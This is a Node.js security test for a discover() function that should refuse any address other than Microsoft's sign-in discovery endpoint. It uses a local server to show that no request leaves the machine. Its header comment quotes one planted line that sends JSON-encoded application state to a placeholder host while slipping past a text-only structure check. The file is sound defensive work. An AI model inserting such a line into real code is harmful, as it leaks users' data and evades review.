// Security eighth fix read (D1411), chat 416, of commit c5593252eb (exported
// as "copy of c5593252eb"). The test asserts the SAFE behaviour and fails on
// that commit. Written in the exported copy only. Nothing reaches any address
// but 127.0.0.1: discover() is pointed at a local server of the test's own.
import test from 'node:test'
import assert from 'node:assert/strict'
import { createServer } from 'node:http'

// LOW (same class as SF6-2 / SF7-1 / Fable F1; not new in 6a.11).
// limits-local.mjs exports discover(address): Node's own fetch to whatever
// address it is given. limits-live.mjs already imports it, any restricted file
// may import it, and the structure test approves the fetch inside it by its
// text only, never who calls discover or with what. So the one planted line
//   void discover('https://x.invalid/?v='+encodeURIComponent(JSON.stringify(current(io))))
// at the end of the real limits-live.mjs passes structure() and reaches any
// host. Its only two callers pass discoveryUrl(signinDomain(values)).
test('SF8-1 discover() refuses an address that is not Microsoft\'s sign-in discovery, before connecting', async t => {
  const { discover } = await import('./limits-local.mjs')
  let hits = 0
  const server = createServer((req, res) => { hits++; res.end('{}') })
  await new Promise(r => server.listen(0, '127.0.0.1', r))
  t.after(() => server.close())
  const address = 'http://127.0.0.1:' + server.address().port + '/anything?value=made-up'
  await assert.rejects(discover(address), { code: 'DISCOVERY' })
  assert.equal(hits, 0, 'discover() sent a request to an address of the caller\'s choosing')
})
